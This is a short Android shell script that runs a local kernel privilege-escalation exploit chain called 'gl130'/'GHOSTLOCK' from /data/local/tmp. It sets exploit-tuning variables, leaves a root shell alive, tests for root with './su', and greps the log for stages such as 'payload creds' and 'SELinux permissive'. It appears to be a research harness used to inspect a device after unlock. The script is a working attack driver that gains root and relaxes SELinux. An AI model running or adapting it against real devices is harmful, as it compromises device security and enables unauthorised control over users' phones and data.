#!/system/bin/sh
# AFU root for inspection.  Runs the default gl130 chain with the root shell
# left alive (no GHOSTLOCK_CHILD_EXIT_SECS), so subsequent commands can read
# /proc/kpageflags, /proc/pagetypeinfo and ls -Z /data/misc/bluedroid.
cd /data/local/tmp || exit 1
L=/data/local/tmp/afu_root_$$.log
rm -f "$L" su glroot.sock glroot.info
(GHOSTLOCK_CE=unlocked GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 \
 GHOSTLOCK_W2_SECOND=realcred GHOSTLOCK_FORCE_W1=1 GHOSTLOCK_FLUSH=1 \
 nohup ./gl130 >>"$L" 2>&1 </dev/null &)
sleep 45
echo "L=$L"
echo "rootprocs=$(ps -A -o USER,NAME 2>/dev/null | grep -c '^root *gl')"
echo "rootprobe=[$(./su -c 'echo ROOT-OK' </dev/null 2>/dev/null | tail -1)]"
grep -aE 'state |reclaim:|route won|prepare_kernel_page|witness|slab |buddy |payload creds|doors open|SELinux permissive|enforce=' "$L" 2>/dev/null | tail -14
